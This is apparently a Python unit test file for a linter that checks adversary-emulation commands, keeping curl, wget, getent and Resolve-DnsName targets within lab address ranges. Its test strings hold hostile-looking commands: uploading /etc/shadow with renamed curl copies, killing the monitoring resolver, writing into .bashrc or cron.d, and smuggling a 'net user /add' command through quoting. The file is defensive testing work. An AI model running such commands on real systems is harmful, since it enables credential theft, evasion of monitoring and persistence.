"""Unit tests for the network-target rules of tools/emulation_lint.py: the stricter target set
(198.51.100.0/24 is text only), curl.exe and its copies on Windows, and the narrow Resolve-DnsName form.

    python -m pytest tests/unit/test_net_dns_lint.py -q
"""

from __future__ import annotations

import re
import sys
import unittest
from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
sys.path.insert(0, str(ROOT / "tools"))

import emulation_lint  # noqa: E402


def lint(command: str) -> list[dict]:
    lt = emulation_lint.Linter("t", command)
    lt.lint()
    return lt.errors


def wlint(command: str) -> list[dict]:
    lt = emulation_lint.WinLinter("t", command)
    lt.lint()
    return lt.errors


CURL_COPY = "Copy-Item $env:SystemRoot\\System32\\curl.exe C:\\visi-tmp\\upd.exe\n"
CURL_CLEANUP = "\nRemove-Item C:\\visi-tmp\\upd.exe"


class Base(unittest.TestCase):
    linter = staticmethod(lint)

    def assertAllowed(self, command: str) -> None:
        self.assertEqual(self.linter(command), [], f"expected a pass for: {command!r}")

    def assertDenied(self, command: str, kind: str | None = "network") -> None:
        errors = self.linter(command)
        self.assertTrue(errors, f"expected a failure for: {command!r}")
        if kind:
            self.assertIn(kind, {e["kind"] for e in errors}, f"{command!r}: {errors}")


class LinuxTargets(Base):
    def test_target_ranges(self):
        self.assertAllowed("curl -s --max-time 2 http://192.0.2.10:4444/ || true")
        self.assertAllowed("curl -s -m 2 http://203.0.113.9/ || true")
        self.assertAllowed("wget -q --timeout=2 -O /dev/null http://pool.invalid/ || true")
        self.assertAllowed("ssh -o BatchMode=yes -o ConnectTimeout=2 lab@203.0.113.9 true || true")

    def test_198_51_100_is_not_a_target(self):
        self.assertDenied("curl -s --max-time 2 http://198.51.100.7/")
        self.assertDenied("wget -q --timeout=2 -O /dev/null http://198.51.100.7/")
        self.assertDenied("ssh -o BatchMode=yes -o ConnectTimeout=2 lab@198.51.100.7 true")
        self.assertDenied("ssh -o BatchMode=yes -o ConnectTimeout=2 -J 198.51.100.7 lab@192.0.2.10 true")
        msg = [e["message"] for e in lint("curl -m 2 http://198.51.100.7/")]
        self.assertIn("only 192.0.2.0/24 and 203.0.113.0/24 addresses", msg[0])

    def test_198_51_100_in_text_and_standins(self):
        self.assertAllowed("echo 198.51.100.7")
        self.assertAllowed("echo 'http://198.51.100.7/x'")
        self.assertAllowed("mkdir -p /tmp/.x\ncp /bin/true /tmp/.x/curl\n/tmp/.x/curl -s http://198.51.100.7/x\n"
                           "rm -rf /tmp/.x")

    def test_copy_of_curl_connects(self):
        self.assertAllowed("mkdir -p /tmp/.x\ncp /usr/bin/curl /tmp/.x/kworker\n"
                           "/tmp/.x/kworker -s --max-time 2 http://192.0.2.10:6667/ || true\nrm -rf /tmp/.x")
        self.assertDenied("mkdir -p /tmp/.x\ncp /usr/bin/curl /tmp/.x/kworker\n"
                          "/tmp/.x/kworker -s --max-time 2 http://198.51.100.7:6667/\nrm -rf /tmp/.x")
        self.assertDenied("mkdir -p /tmp/.x\ncp /usr/bin/curl /tmp/.x/kworker\n"
                          "/tmp/.x/kworker -s http://192.0.2.10:6667/\nrm -rf /tmp/.x")


class LinuxDnsLookups(Base):
    """getent NAME is how a category: dns rule's test makes a query; the resolver that logs it stays up."""

    def test_names(self):
        for db in ("hosts", "ahosts", "ahostsv4", "ahostsv6"):
            self.assertAllowed(f"getent {db} visi.duckdns.org.test || true")
            self.assertDenied(f"getent {db} visi.duckdns.org || true")
        self.assertAllowed("getent ahostsv4 a.example b.invalid")
        self.assertDenied("getent ahostsv4 a.example evil.com")
        self.assertDenied("sudo -u victim getent -s dns hosts evil.com")
        self.assertDenied('getent ahostsv4 "$(cat /tmp/x)"')
        self.assertDenied("echo evil.com | xargs getent hosts")
        self.assertDenied("echo hosts evil.com | xargs getent")
        self.assertAllowed("for h in a.example b.test; do getent hosts $h; done")
        self.assertDenied("for h in a.example evil.com; do getent hosts $h; done")

    def test_other_databases(self):
        self.assertAllowed("getent passwd victim")
        self.assertAllowed("getent group sudo")
        self.assertAllowed('getent passwd "$USER"')
        self.assertAllowed("getent -s files passwd $(id -un)")
        self.assertDenied("getent -s files $(cat /tmp/db) evil.com")
        self.assertDenied("getent $(cat /tmp/db) evil.com")

    def test_unit_names_and_options(self):
        for c in ("systemctl stop '[^a]isi-dns.service'",
                  "systemctl stop 'visi-dn[[:alpha:]].service'",
                  "systemctl stop '*.slice'",
                  "systemctl stop system.slice",
                  "systemctl -s KILL kill visi-dns",
                  "systemctl -t service stop visi-dns",
                  "echo x > /etc/systemd/system/visi-dns.service.wants/a.service",
                  "printf '[Unit]\\nPropagatesStopTo=visi-dns.service\\n' > /etc/systemd/system/visi-demo.service",
                  "getent -is dns $(cat /tmp/db) evil.com"):
            self.assertDenied(c, None)
        for c in ("systemctl stop \"visi-demo-$RANDOM.service\"",
                  "systemctl kill -s \"$S\" visi-demo",
                  "systemctl set-property visi-demo.service CPUQuota=$Q%",
                  "getent -s files passwd $(id -un)"):
            self.assertAllowed(c)

    def test_the_resolver_is_protected(self):
        for c in ("systemctl stop visi-dns", "systemctl stop visi-sink.service", "pkill -f visi-dns", "killall visi-dns",
                  "kill $(pgrep -f visi-dns)", "echo 'nameserver 192.0.2.1' > /etc/resolv.conf", "rm -f /etc/hosts",
                  "systemctl stop 'visi-*'", "systemctl stop visi-dns.servic[e]", "systemctl stop $(echo visi-dns)", "systemctl mask 'audit*'",
                  "kill $(pidof python3)", "echo x > /etc/systemd/system/visi-.service.d/a.conf",
                  "printf '[Unit]\\nConflicts=visi-dns.service\\n' > /etc/systemd/system/visi-demo.service",
                  "echo x > /etc/systemd/system/visi-dns.service", "echo x | tee /etc/systemd/system/visi-net.service.d/a.conf",
                  "cp /tmp/a /etc/systemd/system/visi-s*.service", "echo x >> /var/log/visi-dns/dns.log", "rm -f /usr/local/sbin/visi-dns"):
            self.assertDenied(c, None)
        self.assertAllowed("echo x > /etc/systemd/system/visi-demo.service\nrm -f /etc/systemd/system/visi-demo.service")
        self.assertAllowed("systemctl stop visi-demo.service\nsystemctl stop 'visi-demo*'")


class LinuxFetchConfig(Base):
    def test_write_out_output(self):
        self.assertDenied("curl -m 2 --write-out '%output{>>/root/.bashrc}hi' http://192.0.2.10/ || true", "write")
        self.assertDenied("curl -m 2 -w %output{/tmp/x} http://192.0.2.10/", "write")
        self.assertDenied("curl -m 2 -w @/tmp/f http://192.0.2.10/", "write")
        self.assertDenied("F=x; curl -m 2 -w \"$G\" http://192.0.2.10/", "write")
        self.assertAllowed("curl -s -m 2 -w '%{http_code}' -o /dev/null http://192.0.2.10/ || true")

    def test_zero_timeout_and_next(self):
        for c in ["curl -m 0 http://192.0.2.10/", "curl --max-time 0.0 http://192.0.2.10/",
                  "curl --max-time=00 http://192.0.2.10/", "curl -m 3 -m 0 http://192.0.2.10/",
                  "wget -T 0 http://192.0.2.10/", "wget --timeout=0 http://192.0.2.10/",
                  "curl -m abc http://192.0.2.10/",
                  "curl -m 2 http://192.0.2.10/ -: http://203.0.113.4/",
                  "curl -m 2 http://192.0.2.10/ --next http://203.0.113.4/",
                  "curl -s:m 2 http://192.0.2.10/"]:
            with self.subTest(command=c):
                self.assertDenied(c, "network")
        self.assertAllowed("curl -s -m .5 http://192.0.2.10/ || true")
        self.assertAllowed("wget -q -T 1.5 -O /dev/null http://192.0.2.10/ || true")

    def test_curlrc_files(self):
        for c in ["echo 'output = /etc/cron.d/x' > /home/victim/.curlrc\ncurl -m 2 http://192.0.2.10/",
                  "printf 'x' > /tmp/.x/curlrc", "cp /tmp/a /home/victim/.wgetrc", "touch /tmp/_curlrc",
                  "echo x | tee /tmp/b/wgetrc"]:
            with self.subTest(command=c):
                self.assertDenied(c, "write")

    def test_fetch_variables(self):
        for c in ["export ALL_PROXY=socks5h://x.test; curl -m 2 http://192.0.2.10/",
                  "all_proxy=http://192.0.2.1:3128 curl -m 2 http://192.0.2.10/",
                  "env HTTPS_PROXY=x curl -m 2 http://192.0.2.10/", "http_proxy=x; export http_proxy",
                  "read no_proxy", "export CURL_HOME=/tmp/.x", "WGETRC=/tmp/.x/r wget -T 2 http://192.0.2.10/",
                  "export SSLKEYLOGFILE=/tmp/k", "HOME=/tmp/.x curl -m 2 http://192.0.2.10/",
                  "export XDG_CONFIG_HOME=/tmp/.x"]:
            with self.subTest(command=c):
                self.assertDenied(c, "network")
        self.assertAllowed("echo $HOME")
        self.assertAllowed("echo home")


class WindowsCurl(Base):
    linter = staticmethod(wlint)

    def test_allowed(self):
        for c in ["curl.exe -q -s --max-time 2 http://192.0.2.10:4444/ *> $null",
                  "curl.exe -q -sS -m 2 http://203.0.113.29/x *> $null",
                  "curl.exe -q -m 2 http://pool.invalid/ *> $null",
                  "curl.exe -q -m 2 --url=http://192.0.2.10/ *> $null",
                  "curl.exe -q -m 2 192.0.2.10:3333 *> $null",
                  "C:\\Windows\\System32\\curl.exe -q -m 2 http://192.0.2.10/ *> $null",
                  "& \"$env:SystemRoot\\System32\\curl.exe\" -q -m 2 http://192.0.2.10/ *> $null",
                  "cmd /c \"curl -q -m 2 http://192.0.2.10/ >nul 2>&1\"",
                  CURL_COPY + "& C:\\visi-tmp\\upd.exe -q --max-time 2 http://203.0.113.15:4444/x *> $null" + CURL_CLEANUP,
                  CURL_COPY + "Start-Process C:\\visi-tmp\\upd.exe -ArgumentList '-q -m 2 http://192.0.2.10/' -Wait"
                  + CURL_CLEANUP]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_denied(self):
        for c, kind in [
            ("curl.exe http://192.0.2.10/", "network"),                              # no timeout
            ("curl.exe -m 2 http://198.51.100.7/", "network"),                       # scrubbed lab range
            ("curl.exe -m 2 http://example.com/", "network"),
            ("curl.exe -m 2 http://127.0.0.1/", "network"),
            ("curl.exe -m 2 -x http://192.0.2.1:8080 http://192.0.2.10/", "network"),
            ("curl.exe -m 2 --proxy-user a:b http://192.0.2.10/", "network"),
            ("curl.exe -m 2 --socks5 192.0.2.1:1080 http://192.0.2.10/", "network"),
            ("curl.exe -m 2 --resolve x.test:80:8.8.8.8 http://x.test/", "network"),
            ("curl.exe -m 2 --connect-to x.test:80:192.0.2.1:80 http://x.test/", "network"),
            ("curl.exe -m 2 -K C:\\visi-tmp\\c http://192.0.2.10/", "network"),
            ("curl.exe -m 2 --config C:\\visi-tmp\\c http://192.0.2.10/", "network"),
            ("curl.exe -m 2 --dns-servers 192.0.2.53 http://x.test/", "network"),
            ("curl.exe -m 2 -o C:\\visi-tmp\\x http://192.0.2.10/", "write"),
            ("curl.exe -m 2 -sSo NUL http://192.0.2.10/", "write"),
            ("curl.exe -m 2 --output C:\\visi-tmp\\x http://192.0.2.10/", "write"),
            ("curl.exe -m 2 -O http://192.0.2.10/x", "write"),
            ("curl.exe -m 2 --remote-name http://192.0.2.10/x", "write"),
            ("curl.exe -m 2 -D C:\\Windows\\x http://192.0.2.10/", "write"),
            ("curl.exe -m 2", "network"),                                            # no target
            ("curl.exe -m 2 file://\\\\host.invalid\\s\\x", "network"),
            ("curl.exe -m 2 -T \\\\host.invalid\\s\\x http://192.0.2.10/", "network"),
            ("$u = Get-Date; curl.exe -m 2 $u", "deny-command"),                     # computed
            ("curl -m 2 http://192.0.2.10/", "deny-command"),                        # Invoke-WebRequest alias
            (CURL_COPY + "& C:\\visi-tmp\\upd.exe http://192.0.2.10/" + CURL_CLEANUP, "network"),
            (CURL_COPY + "& C:\\visi-tmp\\upd.exe -m 2 http://198.51.100.7/" + CURL_CLEANUP, "network"),
            (CURL_COPY + "& C:\\visi-tmp\\upd.exe -m 2 -o C:\\visi-tmp\\o http://192.0.2.10/" + CURL_CLEANUP,
             "write"),
        ]:
            with self.subTest(command=c):
                self.assertDenied(c, kind)

    def test_198_51_100_in_text(self):
        self.assertAllowed("Write-Output 'http://198.51.100.7/x'")

    def test_q_first(self):
        # curl.exe reads _curlrc next to itself (so next to a copy) and in the profile unless -q is first
        for c in ["curl.exe -m 2 http://192.0.2.10/ *> $null",
                  "curl.exe -s -q -m 2 http://192.0.2.10/ *> $null",
                  "curl.exe -qs -m 2 http://192.0.2.10/ *> $null",
                  "Set-Content C:\\visi-tmp\\_curlrc -Value 'output = C:\\Windows\\x'\n" + CURL_COPY
                  + "C:\\visi-tmp\\upd.exe -m 2 http://192.0.2.10/" + CURL_CLEANUP]:
            with self.subTest(command=c):
                self.assertDenied(c, "network")
        self.assertAllowed("curl.exe --disable -m 2 http://192.0.2.10/ *> $null")

    def test_write_out_output(self):
        self.assertDenied("curl.exe -q -m 2 -w '%output{C:\\Windows\\x.txt}x' http://192.0.2.10/", "write")
        self.assertDenied("curl.exe -q -m 2 '--write-out=%OUTPUT{C:\\visi-tmp\\x}' http://192.0.2.10/", "write")
        self.assertDenied("curl.exe -q -m 2 -w '@C:\\visi-tmp\\f' http://192.0.2.10/", "write")
        self.assertAllowed("curl.exe -q -m 2 -w '%{http_code}' http://192.0.2.10/ *> $null")

    def test_zero_timeout_and_next(self):
        for c in ["curl.exe -q -m 0 http://192.0.2.10/", "curl.exe -q --max-time 0.0 http://192.0.2.10/",
                  "curl.exe -q -m 0x5 http://192.0.2.10/", "curl.exe -q -m 2 -m 0 http://192.0.2.10/",
                  "curl.exe -q -m 2 http://192.0.2.10/ -: http://203.0.113.4/",
                  "curl.exe -q -m 2 http://192.0.2.10/ --next http://203.0.113.4/"]:
            with self.subTest(command=c):
                self.assertDenied(c, "network")
        self.assertAllowed("curl.exe -q -m 0.5 http://192.0.2.10/ *> $null")

    def test_embedded_double_quotes(self):
        # Windows PowerShell 5.1 does not escape " inside an argument to a native program
        for c in ["curl.exe -q -m 2 'http://192.0.2.10/\" -o \"C:\\Windows\\x y' | Out-Null",
                  "curl.exe -q -m 2 'http://192.0.2.10/\" -K \"C:\\visi-tmp\\c d' | Out-Null",
                  "curl.exe -q -m 2 --url 'http://192.0.2.10/\" --socks5-hostname \"203.0.113.5:1 ' | Out-Null",
                  "net user 'a\" /add \"b c'",
                  "whoami '/a\"b'"]:
            with self.subTest(command=c):
                self.assertDenied(c, "hidden-code")

    def test_proxy_variables(self):
        for c in ["$env:ALL_PROXY = 'socks5h://x.test'\ncurl.exe -q -m 2 http://x.test/",
                  "$env:http_proxy = 'http://192.0.2.1:3128'", "$env:Ws_Proxy = 'x'", "$env:CURL_HOME = 'C:\\visi-tmp'",
                  "$env:SSLKEYLOGFILE = 'C:\\Windows\\k'", "$env:NO_PROXY = '*'"]:
            with self.subTest(command=c):
                self.assertDenied(c, "hidden-code")
        self.assertDenied("New-Item -Path Env:\\ALL_PROXY -Value x", None)


BAD_SCHEMES = ["file", "smb", "smbs", "ldap", "ldaps", "dict", "gopher", "tftp", "telnet", "ftp", "ftps", "scp",
               "sftp", "imap", "pop3", "smtp", "rtsp", "mqtt", "ws", "FILE"]


class FetchSchemes(Base):
    def test_linux_schemes(self):
        for scheme in BAD_SCHEMES:
            for c in [f"curl -s -m 2 {scheme}://192.0.2.10/x || true", f"wget -q -T 2 {scheme}://192.0.2.10/x || true",
                      f"curl -m 2 --url {scheme}://host.invalid/x || true"]:
                with self.subTest(command=c):
                    self.assertDenied(c)
        for c in ["curl -m 2 file:/etc/passwd", "curl -m 2 file:///etc/passwd", "curl -m 2 'smb:\\\\x.test\\s'"]:
            with self.subTest(command=c):
                self.assertDenied(c)
        msg = [e["message"] for e in lint("curl -m 2 gopher://192.0.2.10/")]
        self.assertIn("only http:// and https:// URLs (or no scheme)", msg[0])
        for c in ["curl -s -m 2 HTTP://192.0.2.10/ || true", "curl -s -m 2 https://pool.invalid/ || true",
                  "curl -s -m 2 192.0.2.10:4444 || true", "wget -q -T 2 -O /dev/null https://203.0.113.9/ || true"]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_windows_schemes(self):
        for scheme in BAD_SCHEMES:
            c = f"curl.exe -q -m 2 {scheme}://192.0.2.10/x *> $null"
            with self.subTest(command=c):
                self.assertEqual({e["kind"] for e in wlint(c)}, {"network"}, c)
        for c in ["curl.exe -q -m 2 file:/C:/Windows/win.ini *> $null",
                  "curl.exe -q -m 2 'file:\\\\host.invalid\\s\\x' *> $null"]:
            with self.subTest(command=c):
                self.assertIn("network", {e["kind"] for e in wlint(c)}, c)

    def test_upload_file(self):
        for c in ["curl -m 2 -T /tmp/x http://192.0.2.10/", "curl -m 2 -sST/tmp/x http://192.0.2.10/",
                  "curl -m 2 --upload-file /tmp/x http://192.0.2.10/", "curl -m 2 --upload-file=/tmp/x http://x.test/",
                  "mkdir -p /tmp/.x\ncp /usr/bin/curl /tmp/.x/k\n/tmp/.x/k -m 2 -T /etc/shadow http://192.0.2.10/\n"
                  "rm -rf /tmp/.x"]:
            with self.subTest(command=c):
                self.assertDenied(c)
        for c in ["curl.exe -q -m 2 -T C:\\Windows\\win.ini http://192.0.2.10/ *> $null",
                  "curl.exe -q -m 2 --upload-file C:\\visi-tmp\\x http://192.0.2.10/ *> $null"]:
            with self.subTest(command=c):
                self.assertIn("network", {e["kind"] for e in wlint(c)}, c)
        self.assertIn("-T/--upload-file", lint("curl -m 2 -T /tmp/x http://192.0.2.10/")[0]["message"])


class WindowsCurlTargets(Base):
    linter = staticmethod(wlint)

    def test_allowed(self):
        for c in ["curl.exe -q -m 2 http://192.0.2.10/ *> $null", "curl.exe -q -m 2 https://203.0.113.29/ *> $null",
                  "curl.exe -q -m 2 192.0.2.20 *> $null", "curl.exe -q -m 2 http://192.0.2.29:31337/x *> $null",
                  "curl.exe -q -m 2 203.0.113.10:14444 *> $null", "curl.exe -q -m 2 http://c2.invalid:12345/ *> $null",
                  "curl.exe -q -m 2 --url https://192.0.2.11:8443/ *> $null",
                  CURL_COPY + "& C:\\visi-tmp\\upd.exe -q -m 2 http://203.0.113.12:6667/ *> $null" + CURL_CLEANUP]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_denied(self):
        for c in ["curl.exe -q -m 2 http://192.0.2.9/ *> $null", "curl.exe -q -m 2 http://192.0.2.30/ *> $null",
                  "curl.exe -q -m 2 203.0.113.9 *> $null", "curl.exe -q -m 2 https://203.0.113.200/ *> $null",
                  "curl.exe -q -m 2 http://192.0.2.10:8081/ *> $null", "curl.exe -q -m 2 192.0.2.10:65535 *> $null",
                  "curl.exe -q -m 2 http://192.0.2.10:/ *> $null", "curl.exe -q -m 2 http://192.0.2.10:x/ *> $null",
                  "curl.exe -q -m 2 --url http://192.0.2.10:5355/ *> $null",
                  CURL_COPY + "& C:\\visi-tmp\\upd.exe -q -m 2 http://192.0.2.1:4444/ *> $null" + CURL_CLEANUP]:
            with self.subTest(command=c):
                self.assertDenied(c)
        msg = wlint("curl.exe -q -m 2 http://192.0.2.10:8081/ *> $null")[0]["message"]
        self.assertIn("192.0.2.10-192.0.2.29 or 203.0.113.10-203.0.113.29", msg)
        self.assertIn("4444", msg)

    def test_linux_has_no_port_rule(self):
        self.assertEqual(lint("curl -s -m 2 http://192.0.2.1:8081/ || true"), [])

    def test_ports_match_the_recorder(self):
        ps1 = (ROOT / "tools/range/windows/visi-net.ps1").read_text(encoding="utf-8")
        m = re.search(r"^\$Ports\s*=\s*((?:[0-9]+\s*,\s*)*[0-9]+)", ps1, re.M)
        self.assertIsNotNone(m)
        self.assertEqual(tuple(int(p) for p in re.findall(r"[0-9]+", m.group(1))), emulation_lint.WIN_TEST_PORTS)


class WindowsResolveDnsName(Base):
    linter = staticmethod(wlint)

    def test_allowed(self):
        for c in ["Resolve-DnsName -Name c2.duckdns.test",
                  "Resolve-DnsName -Name x.invalid -Type TXT -DnsOnly -QuickTimeout -NoHostsFile "
                  "-ErrorAction SilentlyContinue",
                  "Resolve-DnsName -Name x.example -Type aaaa -ErrorAction Ignore | Out-Null",
                  "Resolve-DnsName -Name 192.0.2.10 -Type PTR -ea SilentlyContinue",
                  "Resolve-DnsName x.test MX",
                  "$n = 'beacon.test'; Resolve-DnsName -Name $n -Type CNAME",
                  "foreach ($t in 'A', 'SRV') { Resolve-DnsName -Name x.test -Type $t -ErrorAction Ignore }"]:
            with self.subTest(command=c):
                self.assertAllowed(c)

    def test_denied(self):
        for c, kind in [
            ("Resolve-DnsName -Name x.test -Server 192.0.2.53", "network"),
            ("Resolve-DnsName -Name x.test -Server 192.0.2.53 -Type A", "network"),
            ("Resolve-DnsName -Name c2.example.com", "network"),
            ("Resolve-DnsName -Name 198.51.100.7 -Type PTR", "network"),
            ("Resolve-DnsName -Name x.test -Type ANY", "network"),
            ("Resolve-DnsName -Name x.test -Type NS", "network"),
            ("Resolve-DnsName -Name x.test -ErrorAction Stop", "network"),
            ("Resolve-DnsName -Name x.test -Verbose", "network"),
            ("Resolve-DnsName -Name x.test -OutVariable r", "network"),
            ("Resolve-DnsName -Name x.test -CacheOnly", "deny-command"),
            ("Resolve-DnsName -Name x.test -CimSession s", "deny-command"),
            ("Resolve-DnsName -Name x.test A extra", "network"),
            ("'x.test' | Resolve-DnsName", "network"),
            ("Resolve-DnsName -Name (Get-Date)", "network"),
            ("Resolve-DnsName", "network"),
            ("nslookup x.test", "deny-command"),
        ]:
            with self.subTest(command=c):
                self.assertDenied(c, kind)


class FilesOnMain(unittest.TestCase):
    def test_every_emulation_passes(self):
        files = sorted((ROOT / "emulation").glob("*.yaml"))
        self.assertTrue(files)
        for f in files:
            with self.subTest(file=f.name):
                self.assertEqual(emulation_lint.lint_file(f)["errors"], [])


if __name__ == "__main__":
    unittest.main()
